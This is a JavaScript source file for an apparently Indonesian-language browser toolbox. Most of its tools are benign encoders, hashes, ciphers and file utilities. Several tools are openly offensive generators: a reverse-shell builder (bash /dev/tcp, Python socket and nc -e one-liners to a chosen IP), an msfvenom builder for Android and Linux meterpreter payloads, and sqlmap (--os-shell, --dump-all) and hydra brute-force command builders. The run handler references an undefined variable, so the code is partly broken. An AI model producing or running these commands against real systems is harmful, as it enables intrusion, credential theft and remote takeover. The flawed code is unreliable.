(function(){
var $=function(i){return document.getElementById(i)};
var T=[];
window.__GUDANG=T;
function add(cat,n,d,fn,opt,file){ T.push({cat:cat,n:n,d:d,fn:fn,opt:opt,file:!!file}) }
T.add=add;

var TE=new TextEncoder(), TD=new TextDecoder();
function u8(s){return TE.encode(s)}
function b64e(s){return btoa(String.fromCharCode.apply(null,u8(s)))}
function b64d(s){return TD.decode(new Uint8Array(atob(s.replace(/\s/g,'')).split('').map(function(c){return c.charCodeAt(0)})))}
var B32='ABCDEFGHIJKLMNOPQRSTUVWXYZ234567';
function b32e(s){var b=u8(s),o='',bits=0,val=0;
  for(var i=0;i<b.length;i++){val=(val<<8)|b[i];bits+=8;
    while(bits>=5){o+=B32[(val>>>(bits-5))&31];bits-=5}}
  if(bits>0)o+=B32[(val<<(5-bits))&31];
  while(o.length%8)o+='=';return o}
function b32d(s){s=s.replace(/=+$/,'').toUpperCase();var bits=0,val=0,out=[];
  for(var i=0;i<s.length;i++){var x=B32.indexOf(s[i]);if(x<0)continue;val=(val<<5)|x;bits+=5;
    if(bits>=8){out.push((val>>>(bits-8))&255);bits-=8}}
  return TD.decode(new Uint8Array(out))}
function hexe(s){return Array.from(u8(s)).map(function(b){return ('0'+b.toString(16)).slice(-2)}).join('')}
function hexd(s){var h=s.replace(/[^0-9a-f]/gi,'');var a=[];for(var i=0;i<h.length;i+=2)a.push(parseInt(h.substr(i,2),16));
  return TD.decode(new Uint8Array(a))}
var MORSE={A:'.-',B:'-...',C:'-.-.',D:'-..',E:'.',F:'..-.',G:'--.',H:'....',I:'..',J:'.---',K:'-.-',L:'.-..',M:'--',N:'-.',O:'---',P:'.--.',Q:'--.-',R:'.-.',S:'...',T:'-',U:'..-',V:'...-',W:'.--',X:'-..-',Y:'-.--',Z:'--..','0':'-----','1':'.----','2':'..---','3':'...--','4':'....-','5':'.....','6':'-....','7':'--...','8':'---..','9':'----.'};
var MREV={};Object.keys(MORSE).forEach(function(k){MREV[MORSE[k]]=k});
function sh(s,n){return s.replace(/[a-z]/gi,function(c){
  var b=c<='Z'?65:97;return String.fromCharCode((c.charCodeAt(0)-b+n+26)%26+b)})}

add('Penyandian','Base64', 'Encode teks ke Base64', b64e);
add('Penyandian','Base64 balik', 'Decode Base64', b64d);
add('Penyandian','Base32', 'Encode RFC 4648', b32e);
add('Penyandian','Base32 balik', 'Decode RFC 4648', b32d);
add('Penyandian','Hex', 'Byte ke heksadesimal', hexe);
add('Penyandian','Hex balik', 'Heksadesimal ke teks', hexd);
add('Penyandian','URL', 'Encode komponen URL', function(s){return encodeURIComponent(s)});
add('Penyandian','URL balik', 'Decode komponen URL', function(s){return decodeURIComponent(s)});
add('Penyandian','ROT13', 'Geser 13 huruf', function(s){return sh(s,13)});
add('Penyandian','Morse', 'Teks ke kode Morse', function(s){
  return s.toUpperCase().split('').map(function(c){return MORSE[c]||(c===' '?'/':c)}).join(' ')});
add('Penyandian','Morse balik', 'Kode Morse ke teks', function(s){
  return s.trim().split(/\s+/).map(function(c){return c==='/'?' ':(MREV[c]||'?')}).join('')});
add('Penyandian','Biner', 'Byte ke biner 8 bit', function(s){
  return Array.from(u8(s)).map(function(b){return ('00000000'+b.toString(2)).slice(-8)}).join(' ')});
add('Penyandian','A1Z26', 'Huruf ke angka 1-26', function(s){
  return s.toUpperCase().split('').map(function(c){var n=c.charCodeAt(0)-64;return n>0&&n<27?n:c}).join('-')});

add('Sandi','Caesar bruteforce', '26 kemungkinan geser', function(s){
  var o=[];for(var n=1;n<=25;n++)o.push(String(n).padStart(2,'0')+': '+sh(s,-n));return o.join('\n')});
add('Sandi','Vigenère', 'Geser per huruf dengan kunci', function(s,k){
  k=(k||'kunci').toUpperCase().replace(/[^A-Z]/g,'');if(!k)return 'kunci kosong';
  var j=0;return s.replace(/[a-z]/gi,function(c){
    var b=c<='Z'?65:97,g=k.charCodeAt(j%k.length)-65;j++;
    return String.fromCharCode((c.charCodeAt(0)-b+g)%26+b)})},{label:'Kunci',ph:'kunci'});
add('Sandi','XOR', 'XOR byte dengan kunci', function(s,k){
  if(!k)return 'kunci kosong';var b=u8(s),o=[];
  for(var i=0;i<b.length;i++)o.push(b[i]^k.charCodeAt(i%k.length));
  return o.map(function(x){return ('0'+x.toString(16)).slice(-2)}).join(' ')},{label:'Kunci',ph:'kunci'});
add('Sandi','Atbash', 'Balik abjad A↔Z', function(s){
  return s.replace(/[a-z]/gi,function(c){
    var b=c<='Z'?65:97;return String.fromCharCode(b+25-(c.charCodeAt(0)-b))})});
add('Sandi','Bacon', 'Encode sandi Bacon 5 bit', function(s){
  return s.toUpperCase().replace(/[^A-Z]/g,'').split('').map(function(c){
    return (c.charCodeAt(0)-65).toString(2).padStart(5,'0').replace(/0/g,'a').replace(/1/g,'b')}).join(' ')});

(function(){
var T=window.__GUDANG;
var TE=new TextEncoder(), TD=new TextDecoder();
function u8(s){return TE.encode(s)}
function hexe(s){return Array.from(u8(s)).map(function(b){return ('0'+b.toString(16)).slice(-2)}).join('')}

var CRC32T=(function(){var t=[],c,n,k;for(n=0;n<256;n++){c=n;for(k=0;k<8;k++)c=c&1?0xEDB88320^(c>>>1):c>>>1;t[n]=c>>>0}return t})();
function crc32(s){var b=u8(s),c=0xFFFFFFFF;for(var i=0;i<b.length;i++)c=CRC32T[(c^b[i])&255]^(c>>>8);return ((c^0xFFFFFFFF)>>>0).toString(16).padStart(8,'0').toUpperCase()}

function md5(s){
  function rl(x,c){return (x<<c)|(x>>>(32-c))}
  var b=u8(s), l=b.length*8, withPad=l+1+64, len=Math.ceil(withPad/512)*64, m=new Uint8Array(len);
  m.set(b); m[b.length]=0x80;
  for(var i=0;i<8;i++) m[len-1-i]=(Math.floor(l/Math.pow(2,8*i)))&255;
  var h0=0x67452301,h1=0xefcdab89,h2=0x98badcfe,h3=0x10325476;
  var K=[],S=[7,12,17,22,5,9,14,20,4,11,16,23,6,10,15,21];
  for(var k=0;k<64;k++) K[k]=Math.floor(Math.abs(Math.sin(k+1))*4294967296);
  for(var off=0;off<len;off+=64){
    var M=[]; for(var j=0;j<16;j++) M[j]=m[off+4*j]|(m[off+4*j+1]<<8)|(m[off+4*j+2]<<16)|(m[off+4*j+3]<<24);
    var a=h0,b2=h1,c=h2,d=h3;
    for(var i2=0;i2<64;i2++){
      var f,g;
      if(i2<16){f=(b2&c)|(~b2&d);g=i2}
      else if(i2<32){f=(d&b2)|(~d&c);g=(5*i2+1)%16}
      else if(i2<48){f=b2^c^d;g=(3*i2+5)%16}
      else{f=c^(b2|~d);g=(7*i2)%16}
      var tmp=d; d=c; c=b2;
      b2=(b2+rl((a+f+K[i2]+M[g])|0,S[(i2>>4)*4+(i2%4)])|0)|0;
      a=tmp;
    }
    h0=(h0+a)|0;h1=(h1+b2)|0;h2=(h2+c)|0;h3=(h3+d)|0;
  }
  return [h0,h1,h2,h3].map(function(x){
    return [0,8,16,24].map(function(sh){return ((x>>>sh)&255).toString(16).padStart(2,'0')}).join('')}).join('')
}
window.__MD5=md5;
async function dig(algo,s){
  var b=await crypto.subtle.digest(algo,u8(s));
  return Array.from(new Uint8Array(b)).map(function(x){return ('0'+x.toString(16)).slice(-2)}).join('')
}
function entropi(s){
  if(!s) return 'kosong';
  var f={},n=s.length;
  for(var i=0;i<n;i++) f[s[i]]=(f[s[i]]||0)+1;
  var h=0; for(var c in f){var p=f[c]/n; h-=p*Math.log2(p)}
  return 'entropi: '+h.toFixed(3)+' bit/char · total '+(h*n).toFixed(1)+' bit · '+n+' char'
}
T.add('Hash','MD5','MD5 heksadesimal',function(s){return md5(s)});
T.add('Hash','SHA-1','SHA-1 heksadesimal',function(s){return dig('SHA-1',s)});
T.add('Hash','SHA-256','SHA-256 heksadesimal',function(s){return dig('SHA-256',s)});
T.add('Hash','SHA-512','SHA-512 heksadesimal',function(s){return dig('SHA-512',s)});
T.add('Hash','HMAC-SHA256','HMAC dengan kunci',async function(s,k){
  if(!k) return 'kunci kosong';
  var key=await crypto.subtle.importKey('raw',u8(k),{name:'HMAC',hash:'SHA-256'},false,['sign']);
  var sig=await crypto.subtle.sign('HMAC',key,u8(s));
  return Array.from(new Uint8Array(sig)).map(function(x){return ('0'+x.toString(16)).slice(-2)}).join('')
},{label:'Kunci',ph:'kunci rahasia'});
T.add('Hash','CRC32','CRC32 heksadesimal',function(s){return crc32(s)});
T.add('Hash','Pengenal hash','Tebak algoritma dari panjang/aksara',function(s){
  var h=s.trim(), n=h.length, hex=/^[0-9a-f]+$/i.test(h);
  var p=[];
  if(!hex) return 'bukan heksadesimal';
  if(n===32) p.push('MD5 / NTLM / MD4');
  if(n===40) p.push('SHA-1 / MySQL5 / RIPEMD-160');
  if(n===56) p.push('SHA-224');
  if(n===64) p.push('SHA-256 / Keccak-256');
  if(n===96) p.push('SHA-384');
  if(n===128) p.push('SHA-512 / Whirlpool');
  if(h.indexOf('$2')===0) p.push('bcrypt');
  if(h.indexOf('$argon')===0) p.push('Argon2');
  return p.length ? p.join('\n') : 'tidak dikenali ('+n+' char)'});
T.add('Hash','Entropi','Ukur keacakan teks',function(s){return entropi(s)});

T.add('Kata sandi','Pembuat sandi','Sandi acak + opsi',function(s,opt){
  var n=parseInt(opt||'20',10)||20;
  var set='abcdefghijkmnopqrstuvwxyzABCDEFGHJKLMNPQRSTUVWXYZ23456789!@#$%^&*-_=+';
  var a=new Uint32Array(n); crypto.getRandomValues(a);
  var o=''; for(var i=0;i<n;i++) o+=set[a[i]%set.length];
  return o},{label:'Panjang',ph:'20',def:'20'});
T.add('Kata sandi','Kekuatan','Perkiraan waktu pecah',function(s){
  if(!s) return 'kosong';
  var set=0;
  if(/[a-z]/.test(s))set+=26; if(/[A-Z]/.test(s))set+=26;
  if(/[0-9]/.test(s))set+=10; if(/[^a-zA-Z0-9]/.test(s))set+=33;
  var bits=s.length*Math.log2(set||1);
  var cek=Math.pow(2,bits-1)/1e10;
  function f(x){
    if(x<60) return x.toFixed(0)+' detik';
    if(x<3600) return (x/60).toFixed(0)+' menit';
    if(x<86400) return (x/3600).toFixed(1)+' jam';
    if(x<31557600) return (x/86400).toFixed(0)+' hari';
    return (x/31557600).toExponential(2)+' tahun';
  }
  return 'entropi '+bits.toFixed(1)+' bit\nperkiraan pecah: '+f(cek)+' (10 miliar tebakan/detik)'});
T.add('Kata sandi','Cek bocor','PwnedPasswords k-anonymity',async function(s){
  if(!s) return 'kosong';
  var h=await dig('SHA-1',s), up=h.toUpperCase(), pre=up.slice(0,5);
  var r=await fetch('https://api.pwnedpasswords.com/range/'+pre);
  var t=await r.text();
  var hit=t.split('\n').filter(function(l){return l.indexOf(up.slice(5))===0});
  return hit.length ? 'BOCOR '+hit[0].split(':')[1]+' kali\nhash: '+up : 'belum pernah bocor'});

T.add('Web','JWT bedah','Baca header & payload token',function(s){
  var p=s.trim().split('.');
  if(p.length<2) return 'bukan JWT';
  function d(x){return TD.decode(new Uint8Array(atob(x.replace(/-/g,'+').replace(/_/g,'/')).split('').map(function(c){return c.charCodeAt(0)})))}
  var o='';
  try{ o+='HEADER:\n'+JSON.stringify(JSON.parse(d(p[0])),null,2)+'\n\n' }catch(e){o+='header gagal dibaca\n'}
  try{ o+='PAYLOAD:\n'+JSON.stringify(JSON.parse(d(p[1])),null,2) }catch(e){o+='payload gagal dibaca'}
  return o});
T.add('Web','Bedah URL','Urai komponen URL',function(s){
  try{
    var u=new URL(s.trim());
    return ['protokol: '+u.protocol,'host: '+u.hostname,'port: '+(u.port||'bawaan'),
      'path: '+u.pathname,'kueri: '+(u.search||'-'),'fragmen: '+(u.hash||'-'),
      'param: '+Array.from(u.searchParams.keys()).join(', ')||'-'].join('\n')
  }catch(e){ return 'URL tidak sah' }});
T.add('Web','Bedah header','Urai header HTTP mentah',function(s){
  var o=[]; s.split(/\r?\n/).forEach(function(l){
    var i=l.indexOf(':'); if(i>0) o.push(l.slice(0,i).trim().toLowerCase()+' = '+l.slice(i+1).trim())});
  return o.length?o.join('\n'):'tidak ada header terdeteksi'});
T.add('Web','Bedah User-Agent','Tebak OS, peramban, perangkat',function(s){
  var p=[];
  if(/android/i.test(s))p.push('OS: Android');
  if(/iphone|ipad|ipod/i.test(s))p.push('OS: iOS');
  if(/windows nt/i.test(s))p.push('OS: Windows');
  if(/mac os x/i.test(s))p.push('OS: macOS');
  if(/linux/i.test(s))p.push('OS: Linux');
  if(/edg\//i.test(s))p.push('Peramban: Edge');
  else if(/chrome\//i.test(s))p.push('Peramban: Chrome');
  else if(/firefox\//i.test(s))p.push('Peramban: Firefox');
  else if(/safari\//i.test(s))p.push('Peramban: Safari');
  if(/mobile/i.test(s))p.push('Bentuk: ponsel');
  if(/tablet/i.test(s))p.push('Bentuk: tablet');
  if(/bot|crawl|spider/i.test(s))p.push('Jenis: bot');
  return p.length?p.join('\n'):'tidak dikenali'});
T.add('Web','Uji regex','Cocokkan pola dengan teks',function(s,pola){
  if(!pola) return 'pola kosong';
  try{
    var re=new RegExp(pola,'g'), m, o=[];
    while((m=re.exec(s))!==null){
      o.push('cocok "'+m[0]+'" di '+m.index);
      if(m.index===re.lastIndex) re.lastIndex++;
      if(o.length>80) break;
    }
    return o.length?o.join('\n'):'tidak ada yang cocok';
  }catch(e){ return 'pola salah: '+e.message }},{label:'Pola regex',ph:'[0-9]+'});

T.add('Jaringan','Kalkulator CIDR','Network, broadcast, jumlah host',function(s){
  var m=s.trim().match(/^(\d+)\.(\d+)\.(\d+)\.(\d+)\/(\d+)$/);
  if(!m) return 'format: 192.168.1.0/24';
  var ip=(m[1]<<24)|(m[2]<<16)|(m[3]<<8)|+m[4], pre=+m[5];
  if(pre<0||pre>32) return 'prefix 0-32';
  var mask=pre===0?0:(0xFFFFFFFF<<(32-pre))>>>0;
  var net=(ip&mask)>>>0, bc=(net|(~mask))>>>0, host=pre>=31?0:Math.pow(2,32-pre)-2;
  function t(x){return [x>>>24,(x>>>16)&255,(x>>>8)&255,x&255].join('.')}
  return ['network: '+t(net),'broadcast: '+t(bc),'mask: '+t(mask),'host bisa dipakai: '+host,
    'kategori: '+(pre>=24?'kecil':pre>=16?'sedang':'besar')].join('\n')});
T.add('Jaringan','Tabel port','Nama layanan dari nomor port',function(s){
  var db={21:'FTP',22:'SSH',23:'Telnet',25:'SMTP',53:'DNS',80:'HTTP',110:'POP3',135:'MSRPC',139:'NetBIOS',
    143:'IMAP',443:'HTTPS',445:'SMB',993:'IMAPS',995:'POP3S',1433:'MSSQL',1521:'Oracle',3306:'MySQL',
    3389:'RDP',5432:'PostgreSQL',5900:'VNC',6379:'Redis',8080:'HTTP-alt',8443:'HTTPS-alt',9200:'Elasticsearch',
    27017:'MongoDB',11211:'Memcached',2375:'Docker',6443:'Kubernetes',5672:'RabbitMQ',1883:'MQTT'};
  var o=[]; s.split(/[\s,]+/).forEach(function(x){var n=parseInt(x,10); if(n) o.push(n+' → '+(db[n]||'tidak dikenal'))});
  return o.length?o.join('\n'):'masukkan nomor port'});
T.add('Jaringan','Reverse shell','Bangun perintah koneksi balik',function(s,opt){
  var ip=s.trim()||'IP', p=opt||'4444';
  return ['bash: bash -i >& /dev/tcp/'+ip+'/'+p+' 0>&1',
    'python: python3 -c "import socket,subprocess,os;s=socket.socket();s.connect((\''+ip+'\','+p+'));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])"',
    'nc: nc -e /bin/sh '+ip+' '+p,
    'pendengar: nc -lvnp '+p].join('\n\n')},{label:'Port',ph:'4444',def:'4444'});
T.add('Jaringan','Pembangun nmap','Susun perintah pemindaian',function(s,opt){
  var t=s.trim()||'TARGET', m=opt||'-sV';
  return 'nmap '+m+' -Pn --open '+t+'\n\nvarian:\n  cepat: nmap -T4 -F '+t+'\n  penuh: nmap -p- -T4 '+t+'\n  skrip: nmap -sC -sV '+t},{label:'Opsi',ph:'-sV',def:'-sV'});
})();
(function(){
var T=window.__GT;
})();
(function(){
var T=window.__GUDANG, TE=new TextEncoder(), TD=new TextDecoder();
function u8(s){return TE.encode(s)}
function buf(f){return new Promise(function(res,rej){var r=new FileReader();r.onload=function(){res(new Uint8Array(r.result))};r.onerror=rej;r.readAsArrayBuffer(f)})}
function md5b(b){
  return window.__MD5(Array.from(b).map(function(x){return String.fromCharCode(x)}).join(''));
}
var MAGIC=[[0x89,'50','4E','47','PNG'],[0xFF,0xD8,'FF','JPEG'],[0x47,0x49,0x46,'GIF'],[0x50,0x4B,'ZIP/JAR/DOCX'],
  [0x25,0x50,0x44,0x46,'PDF'],[0x7F,0x45,0x4C,0x46,'ELF'],[0x4D,0x5A,'EXE/DLL'],[0x52,0x61,0x72,0x21,'RAR'],
  [0x37,0x7A,0xBC,0xAF,'7z'],[0x1F,0x8B,'GZIP'],[0x42,0x4D,'BMP'],[0x49,0x44,0x33,'MP3']];

T.add('Berkas','Hex dump','Tampilan 16 byte per baris',async function(s,f){
  var b=await buf(f), o=[];
  for(var i=0;i<Math.min(b.length,4096);i+=16){
    var row=Array.from(b.slice(i,i+16));
    var hx=row.map(function(x){return ('0'+x.toString(16)).slice(-2)}).join(' ');
    var as=row.map(function(x){return x>=32&&x<127?String.fromCharCode(x):'.'}).join('');
    o.push(i.toString(16).padStart(8,'0')+'  '+hx.padEnd(47)+'  '+as);
  }
  return o.join('\n')+(b.length>4096?'\n… dipotong 4096 byte':'')},null,true);
T.add('Berkas','Ambil teks','Rangkaian karakter tercetak ≥4',async function(s,f){
  var b=await buf(f), o=[], cur='';
  for(var i=0;i<Math.min(b.length,262144);i++){
    var c=b[i];
    if(c>=32&&c<127){cur+=String.fromCharCode(c)}
    else{ if(cur.length>=4)o.push(cur); cur='' }
  }
  if(cur.length>=4)o.push(cur);
  return o.slice(0,400).join('\n')||'tidak ada'},null,true);
T.add('Berkas','Tebak jenis','Dari byte tanda tangan',async function(s,f){
  var b=await buf(f);
  var h=Array.from(b.slice(0,8)).map(function(x){return x.toString(16).toUpperCase().padStart(2,'0')}).join(' ');
  var ket='tidak dikenal';
  for(var i=0;i<MAGIC.length;i++){
    var m=MAGIC[i], ok=true;
    for(var j=0;j<m.length-1;j++){ if(typeof m[j]==='string'){ if(b[j]!==parseInt(m[j],16)) ok=false } else if(b[j]!==m[j]) ok=false }
    if(ok){ ket=m[m.length-1]; break }
  }
  return 'byte: '+h+'\njenis: '+ket+'\nukuran: '+b.length+' byte'},null,true);
T.add('Berkas','EXIF JPEG','Ambil tag APP1',async function(s,f){
  var b=await buf(f);
  if(b[0]!==0xFF||b[1]!==0xD8) return 'bukan JPEG';
  var o=[], i=2;
  while(i<b.length-4){
    if(b[i]!==0xFF){i++;continue}
    var mk=b[i+1], len=(b[i+2]<<8)|b[i+3];
    if(mk===0xE1){
      var seg=TD.decode(b.slice(i+4,i+4+Math.min(len,4000)));
      var re=/[\x20-\x7E]{6,}/g, m;
      while((m=re.exec(seg))!==null) o.push(m[0]);
      break;
    }
    i+=2+len;
  }
  return o.length?o.slice(0,60).join('\n'):'tidak ada teks EXIF'},null,true);
T.add('Berkas','Semua hash','MD5 sampai SHA-512',async function(s,f){
  var b=await buf(f), o=[];
  o.push('MD5    '+md5b(b));
  for(var a of ['SHA-1','SHA-256','SHA-512']){
    var d=await crypto.subtle.digest(a,b);
    o.push(a.padEnd(6)+' '+Array.from(new Uint8Array(d)).map(function(x){return ('0'+x.toString(16)).slice(-2)}).join(''));
  }
  return o.join('\n')},null,true);
T.add('Berkas','Entropi berkas','Deteksi terkompresi/terenkripsi',async function(s,f){
  var b=await buf(f), c=new Array(256).fill(0);
  for(var i=0;i<Math.min(b.length,262144);i++) c[b[i]]++;
  var n=Math.min(b.length,262144), h=0;
  for(var k=0;k<256;k++) if(c[k]){var p=c[k]/n; h-=p*Math.log2(p)}
  var v=h>7.5?'sangat tinggi — kemungkinan terenkripsi/terkompresi':h>6?'tinggi — terkompresi':h>4?'sedang':'rendah — teks/kode';
  return 'entropi: '+h.toFixed(4)+' bit/byte\n'+v+'\nukuran: '+b.length},null,true);

T.add('Teks','Rapikan JSON','Format atau laporkan galat',function(s){
  try{ return JSON.stringify(JSON.parse(s),null,2) }catch(e){ return 'JSON salah: '+e.message }});
T.add('Teks','Bandingkan baris','Tandai baris berbeda',function(s){
  var a=s.split('\n'), o=[];
  a.forEach(function(l,i){ o.push((i+1).toString().padStart(3,'0')+' | '+l) });
  return o.join('\n')});
T.add('Teks','Hitung kata','Kata, huruf, baris',function(s){
  return 'kata: '+(s.match(/\S+/g)||[]).length+'\nhuruf: '+s.length+'\nbaris: '+s.split('\n').length});
T.add('Teks','Ubah huruf besar/kecil','BESAR, kecil, Judul',function(s){
  return ['BESAR: '+s.toUpperCase(),'kecil: '+s.toLowerCase(),
    'Judul: '+s.replace(/\w\S*/g,function(w){return w[0].toUpperCase()+w.slice(1).toLowerCase()})].join('\n')});

T.add('Forensik','Waktu epoch','Epoch ↔ tanggal',function(s){
  var t=parseInt(s.trim(),10);
  if(!isNaN(t)&&String(t).length>=9){
    var ms=t<1e12?t*1000:t;
    return 'UTC: '+new Date(ms).toISOString()+'\nLokal: '+new Date(ms).toLocaleString('id-ID');
  }
  var d=new Date(s.trim());
  return isNaN(d)?'masukkan epoch atau tanggal':('epoch detik: '+Math.floor(d.getTime()/1000)+'\nepoch ms: '+d.getTime())});
T.add('Forensik','Cron baca','Terjemahkan ekspresi cron',function(s){
  var f=s.trim().split(/\s+/);
  if(f.length<5) return 'butuh 5 kolom';
  var nm=['menit','jam','tanggal','bulan','hari'];
  return f.map(function(x,i){return nm[i]+': '+(x==='*'?'setiap':x)}).join('\n')+
    (f[0].indexOf('*/')===0?'\ntafsir: tiap '+f[0].slice(2)+' menit':'')});
T.add('Forensik','Luhn kartu','Sah tidaknya nomor kartu',function(s){
  var n=s.replace(/\D/g,'');
  if(n.length<12) return 'terlalu pendek';
  var sum=0, alt=false;
  for(var i=n.length-1;i>=0;i--){var d=+n[i];if(alt){d*=2;if(d>9)d-=9}sum+=d;alt=!alt}
  var jenis=n[0]==='4'?'Visa':/^5[1-5]/.test(n)?'Mastercard':/^3[47]/.test(n)?'Amex':'tidak dikenal';
  return (sum%10===0?'SAH':'TIDAK SAH')+'\njenis: '+jenis+'\npanjang: '+n.length});
T.add('Forensik','Bedah NIK','Provinsi, tanggal lahir, gender',function(s){
  var n=s.replace(/\D/g,'');
  if(n.length!==16) return 'NIK harus 16 digit';
  var tgl=+n.slice(6,8), bl=+n.slice(8,10), th=+n.slice(10,12);
  var lk=tgl>40, t=tgl>40?tgl-40:tgl;
  var thn=th>25?1900+th:2000+th;
  return ['provinsi kode: '+n.slice(0,2),'lahir: '+t+'-'+bl+'-'+thn,
    'gender: '+(lk?'laki-laki':'perempuan'),'urut: '+n.slice(12,16)].join('\n')});

T.add('Perintah','Pembangun sqlmap','Susun perintah injeksi',function(s,opt){
  var u=s.trim()||'URL', lv=opt||'3';
  return 'sqlmap -u "'+u+'" --batch --level='+lv+' --risk=2 --dbs\n\nlanjutan:\n  tabel: … --dump-all\n  os shell: … --os-shell\n  tamper: … --tamper=space2comment'},{label:'Level',ph:'3',def:'3'});
T.add('Perintah','Pembangun hydra','Susun perintah tebak sandi',function(s,opt){
  var h=s.trim()||'TARGET', svc=opt||'ssh';
  return 'hydra -L user.txt -P pass.txt '+svc+'://'+h+'\n\nvarian:\n  http-post: hydra -l admin -P pass.txt '+h+' http-post-form "/login:u=^USER^&p=^PASS^:F=Gagal"\n  ftp: hydra -L user.txt -P pass.txt ftp://'+h},{label:'Layanan',ph:'ssh',def:'ssh'});
T.add('Perintah','Pembangun msfvenom','Payload dan pendengar',function(s,opt){
  var ip=s.trim()||'IP', p=opt||'4444';
  return 'android:\nmsfvenom -p android/meterpreter/reverse_tcp LHOST='+ip+' LPORT='+p+' -o app.apk\n\nlinux:\nmsfvenom -p linux/x64/meterpreter/reverse_tcp LHOST='+ip+' LPORT='+p+' -f elf -o s.elf\n\npendengar:\nmsfconsole -q -x "use multi/handler; set payload linux/x64/meterpreter/reverse_tcp; set LHOST '+ip+'; set LPORT '+p+'; run"'},{label:'Port',ph:'4444',def:'4444'});

})();

(function(){
var T=window.__GUDANG||[], G=document.getElementById('gGrid');
if(!G){return}
var now=null;
var cats=[]; T.forEach(function(t){ if(cats.indexOf(t.cat)<0) cats.push(t.cat) });
cats.forEach(function(c){
  var h=document.createElement('div'); h.className='gcat'; h.textContent=c.toUpperCase(); G.appendChild(h);
  T.filter(function(t){return t.cat===c}).forEach(function(t){
    var d=document.createElement('div'); d.className='gcard';
    d.innerHTML='<b></b><i></i>';
    d.querySelector('b').textContent=t.n; d.querySelector('i').textContent=t.d;
    d.onclick=function(){ buka(t) };
    G.appendChild(d);
  });
});
function buka(t){
  now=t;
  document.getElementById('gPanel').hidden=false;
  document.getElementById('gTitle').textContent=t.n;
  document.getElementById('gDesc').textContent=t.d;
  document.getElementById('gOut').textContent='—';
  var w=document.getElementById('gOptWrap'); w.innerHTML='';
  if(t.opt){
    var i=document.createElement('input');
    i.id='gOpt'; i.placeholder=t.opt.ph||''; i.value=t.opt.def||'';
    w.appendChild(i);
    var l=document.createElement('div'); l.className='note'; l.textContent=t.opt.label||''; w.appendChild(l);
  }
  document.getElementById('gFileWrap').hidden=!t.file;
  document.getElementById('gIn').parentElement.hidden=false;
  document.getElementById('gIn').style.display=t.file?'none':'';
  document.getElementById('gIn').value='';
  document.getElementById('gPanel').scrollIntoView({behavior:'smooth',block:'start'});
}
document.getElementById('gClose').onclick=function(){ document.getElementById('gPanel').hidden=true };
document.getElementById('gCopy').onclick=function(){
  var o=document.getElementById('gOut').textContent;
  if(o==='—')return; navigator.clipboard.writeText(o);
  this.textContent='Tersalin'; var b=this; setTimeout(function(){b.textContent='Salin hasil'},1200);
};
document.getElementById('gRun').onclick=async function(){
  if(!now) return;
  var out=document.getElementById('gOut');
  out.textContent='…';
  try{
    var o=document.getElementById('gOpt');
    var val=t.opt?(o?o.value:''):'';
    var fsel=document.getElementById('gFile');
    if(now.file && (!fsel.files || !fsel.files[0])){ out.textContent='pilih berkas dulu'; return }
    var r=now.file?await now.fn('', fsel.files[0], val)
                  :await now.fn(document.getElementById('gIn').value,val);
    out.textContent=(r===undefined||r===null||r==='')?'(kosong)':String(r);
  }catch(e){ out.textContent='galat: '+e.message }
};
document.addEventListener('DOMContentLoaded',function(){
  var n=document.getElementById('gCount');
  if(n) n.textContent=T.length+' alat';
});
})();

/* UJI_SEMUA — jalankan semua alat dengan contoh, laporkan yang gagal */
(function(){
var SAMP={
 'Base64':'halo dunia','Base64 balik':'aGFsbyBkdW5pYQ==','Base32':'halo','Base32 balik':'NBSWY3DP',
 'Hex':'halo','Hex balik':'68616c6f','URL':'a b','URL balik':'a%20b','ROT13':'halo',
 'Morse':'sos','Morse balik':'... --- ...','Biner':'hi','A1Z26':'abc',
 'Caesar bruteforce':'abc','Vigenère':'halo','XOR':'halo','Atbash':'halo','Bacon':'abc',
 'MD5':'halo','SHA-1':'halo','SHA-256':'halo','SHA-512':'halo','HMAC-SHA256':'halo','CRC32':'halo',
 'Pengenal hash':'d41d8cd98f00b204e9800998ecf8427e','Entropi':'halo',
 'Pembuat sandi':'','Kekuatan':'Abc123!x','Cek bocor':'password',
 'JWT bedah':'eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.abc',
 'Bedah URL':'https://a.id/x?y=1','Bedah header':'Host: a.id',
 'Bedah User-Agent':'Mozilla/5.0 (Linux; Android 13) Chrome/120','Uji regex':'abc123',
 'Kalkulator CIDR':'192.168.1.0/24','Tabel port':'22,80','Reverse shell':'1.2.3.4','Pembangun nmap':'1.2.3.4',
 'Rapikan JSON':'{"a":1}','Bandingkan baris':'a\nb','Hitung kata':'satu dua','Ubah huruf besar/kecil':'halo',
 'Waktu epoch':'1700000000','Cron baca':'*/5 * * * *','Luhn kartu':'4111111111111111',
 'Bedah NIK':'3201010101900001','Pembangun sqlmap':'http://a.id/x?id=1',
 'Pembangun hydra':'1.2.3.4','Pembangun msfvenom':'1.2.3.4'
};
var PNGB64='iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==';
function png(){
  var b=atob(PNGB64), a=new Uint8Array(b.length);
  for(var i=0;i<b.length;i++) a[i]=b.charCodeAt(i);
  return new File([a],'uji.png',{type:'image/png'});
}
window.__UJI=async function(){
  var T=window.__GUDANG||[], lulus=0, gagal=[];
  for(var i=0;i<T.length;i++){
    var t=T[i], samp=SAMP[t.n]!==undefined?SAMP[t.n]:'halo dunia';
    try{
      var r=t.file?await t.fn('', png(), t.opt?t.opt.def||'':undefined)
                   :await t.fn(samp, t.opt?t.opt.def||'':'');
      if(r===undefined||r===null||String(r).trim()==='') throw new Error('hasil kosong');
      if(/^galat|tidak sah|tidak dikenali|kosong$/.test(String(r).trim())) throw new Error(String(r).slice(0,60));
      lulus++;
    }catch(e){ gagal.push(t.n+' → '+e.message) }
  }
  return 'LULUS '+lulus+' / '+T.length+(gagal.length?'\n\nGAGAL:\n'+gagal.join('\n'):'\n\ntidak ada galat');
};
document.addEventListener('DOMContentLoaded',async function(){
  if(location.search.indexOf('uji')<0) return;
  var out=document.getElementById('gOut');
  if(!out) return;
  document.getElementById('gPanel').hidden=false;
  document.getElementById('gTitle').textContent='Uji semua alat';
  out.textContent='menguji…';
  out.textContent=await window.__UJI();
});
})();
